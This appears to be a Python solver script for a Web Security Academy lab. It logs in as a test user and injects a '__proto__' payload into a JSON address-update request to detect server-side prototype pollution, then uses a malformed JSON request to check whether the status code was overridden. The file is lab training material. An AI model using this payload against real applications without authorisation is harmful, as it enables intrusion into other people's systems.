# python prototype_pollution_solution_7.py -t https://0aea007504a470af82bb1a2c005f0063.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import argparse
import re


class PrototypePollutionExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=True
        )

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    def login(self):
        res = self.session.get(f"{self.url}/login")
        csrf = self.extract_csrf_token(res.text)

        data = {
            "username": self.username,
            "password": self.password
        }
        if csrf:
            data["csrf"] = csrf

        res = self.session.post(
            f"{self.url}/login",
            json=data
        )
        return res

    def get_session_cookie(self):
        for cookie in self.session.cookies.jar:
            if cookie.name == "session":
                return cookie.value
        return None

    def change_address(self, prototype_payload=None):
        session_id = self.get_session_cookie()
        body = {
            "address_line_1": "Wiener HQ",
            "address_line_2": "One Wiener Way",
            "city": "Wienerville",
            "postcode": "BU1 1RP",
            "country": "UK",
            "sessionId": session_id
        }
        if prototype_payload:
            body["__proto__"] = prototype_payload

        res = self.session.post(
            f"{self.url}/my-account/change-address",
            json=body
        )
        return res

    def trigger_error_response(self):
        session_id = self.get_session_cookie()
        malformed_body = (
            '{"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way",'
            '"city":"Wienerville","postcode":"BU1 1RP","country":"UK"'
            '"sessionId":"' + session_id + '"}'
        )
        res = self.session.post(
            f"{self.url}/my-account/change-address",
            content=malformed_body,
            headers={"Content-Type": "application/json"}
        )
        return res

    def detect_prototype_pollution_via_status(self, status_code=510):
        self.change_address(prototype_payload={"status": status_code})
        res = self.trigger_error_response()
        return res, res.status_code == status_code

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: Detecting server-side prototype pollution without polluted property reflection")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(args.target, args.username, args.password, args.proxy)

    print("\n[*] STEP 1: Login as wiener")
    res = exploit.login()
    print(f"[*] Login → {res.status_code}")
    print(f"[*] Session cookie: {exploit.get_session_cookie()}")

    print("\n[*] STEP 2: Detect prototype pollution via status property")
    res, status_overridden = exploit.detect_prototype_pollution_via_status(510)
    print(f"[*] Malformed JSON request → {res.status_code}")
    print(f"[*] Status overridden to 510: {status_overridden}")

    print("\n[*] STEP 3: Check lab status")
    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] check_solved() failed - likely no session cookie (expected)")
        print(f"    Open in browser: {exploit.url}")


if __name__ == "__main__":
    main()